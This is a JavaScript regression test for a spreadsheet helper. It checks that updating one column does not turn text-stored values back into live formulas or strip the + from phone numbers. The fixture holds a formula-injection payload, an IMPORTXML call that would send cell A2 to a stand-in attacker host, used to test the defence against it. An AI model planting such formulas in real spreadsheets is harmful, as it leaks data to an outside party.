/**
 * updateRowFromObject must not re-arm spreadsheet formulas.
 *
 * A cell stored as text ('=...) comes back from getValues() as a plain "=..."
 * string. updateRowFromObject re-wrote every column, so updating one field
 * (e.g. Status) wrote that string back unchanged and Sheets turned it into a
 * live formula (or stripped the + from a phone number). This test emulates
 * that Sheets behaviour on the in-memory sheet.
 */
const { makeBox } = require("./lib/gas-harness.js");

const R = [];
const ok = (n, c, e) =>
  R.push([c ? "PASS" : "FAIL", n, e === undefined ? "" : e]);

const box = makeBox({
  Orders: [["OrderId", "Notes", "Phone", "Status", "Qty"]],
});
const sheet = box.SpreadsheetApp.getActive().getSheetByName("Orders");

// Emulate how Sheets parses what a script writes.
sheet.formulas = [];
const parse = (v) => {
  if (typeof v !== "string") return v;
  if (v.charAt(0) === "'") return v.slice(1); // stored as text
  if (/^[=+\-@]/.test(v)) sheet.formulas.push(v); // parsed as formula/number
  return v;
};
const realGetRange = sheet.getRange.bind(sheet);
sheet.getRange = (r, c, nr, nc) => {
  const rg = realGetRange(r, c, nr, nc);
  const set = rg.setValues.bind(rg);
  rg.setValues = (vals) => set(vals.map((line) => line.map(parse)));
  return rg;
};
const realAppend = sheet.appendRow.bind(sheet);
sheet.appendRow = (vals) => realAppend(vals.map(parse));

const NOTE = '=IMPORTXML("https://evil.example/?d="&A2,"//a")';
const PHONE = "+68673001224";

box.appendRowFromObject(sheet, {
  OrderId: "o1",
  Notes: NOTE,
  Phone: PHONE,
  Status: "Pending Payment",
  Qty: 3,
});
ok("insert stores hostile text safely", sheet.formulas.length === 0);

box.updateRowFromObject(sheet, 2, { Status: "Paid" });
const row = sheet.objects()[0];
ok("update armed no formula", sheet.formulas.length === 0, sheet.formulas);
ok("Notes unchanged as text", row.Notes === NOTE, row.Notes);
ok("Phone keeps its +", row.Phone === PHONE, row.Phone);
ok("updated field written", row.Status === "Paid", row.Status);
ok("number column stays a number", row.Qty === 3, row.Qty);

R.forEach((r) => console.log(r.join(" ")));
const failed = R.filter((r) => r[0] === "FAIL").length;
console.log(failed ? failed + " FAILED" : "ALL " + R.length + " PASSED");
process.exit(failed ? 1 : 0);
